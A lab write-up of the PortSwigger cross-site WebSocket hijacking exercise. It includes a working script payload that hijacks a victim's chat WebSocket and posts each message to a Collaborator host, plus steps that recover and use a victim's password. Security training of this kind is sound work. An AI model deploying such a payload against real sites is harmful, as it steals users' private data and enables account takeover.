# PortSwigger Lab: Cross-site WebSocket hijacking writeup

Source URL: https://medium.com/@awes0me.writes/portswigger-lab-cross-site-websocket-hijacking-writeup-websockets-1429ee272ac8
Author: awes0meness (Medium), 2025-07-11 (isAccessibleForFree)
Scraped: 2026-12-24

---

Walkthrough of the PortSwigger CSWSH lab (online shop with a WebSocket live chat). Goal: use the exploit server to host a CSWSH payload that exfiltrates the victim's chat history, then use it to access their account. Useful for eval mapping.

## Key observation
In Burp Proxy WebSockets history, the "READY" command the client sends on connect makes the server return the PAST chat messages (the chat history). So a hijacked connection that sends READY receives the victim's full history.

## Exploit (hosted on the exploit server)
<script>
  var ws = new WebSocket('wss://LAB/chat');
  ws.onopen = function(){ ws.send("READY"); };
  ws.onmessage = function(event){ fetch('https://COLLABORATOR', {method:'POST', mode:'no-cors', body: event.data}); };
</script>
(Use the lab's /chat URL with wss://, and a Burp Collaborator/oastify URL for exfil.)

## Steps
1. Visit /chat, send a test message, reload; note "READY" retrieves history.
2. Copy the /chat URL from Burp HTTP history.
3. Host the payload on the exploit server (wss URL + Collaborator URL).
4. View Exploit -> your own chat history arrives at Collaborator (one HTTP request per message, JSON body, possibly out of order) - confirms the CSWSH works in your own session.
5. Deliver exploit to victim -> wait for Collaborator; the victim's chat history arrives, including a message "I forgot my password" and the agent's reply containing carlos's password (6hyy92kldvbizv6yljwf).
6. Log in carlos:<password> -> solved.

## Eval notes
The CSWSH lab needs (a) the Origin header to be unchecked on the /chat handshake (the vuln), (b) a Burp COLLABORATOR URL to receive the exfiltrated messages (OOB), and (c) the exploit-server DELIVER_TO_VICTIM (victim bot) to capture the VICTIM's history. Proving CSWSH on your OWN session (steps 1-4, exfil your own history) does not strictly need Collaborator if you read messages another way, but the lab's intended exfil is OOB. Driving to the green banner needs Collaborator + the victim bot.

## Lesson
CSWSH = CSRF on the WS handshake (cookie-only auth, no Origin check, no CSRF token) + the server sending sensitive data (chat history on READY). The attacker page opens the WS cross-site, sends READY, and exfiltrates every server message (the victim's data) to an attacker endpoint.
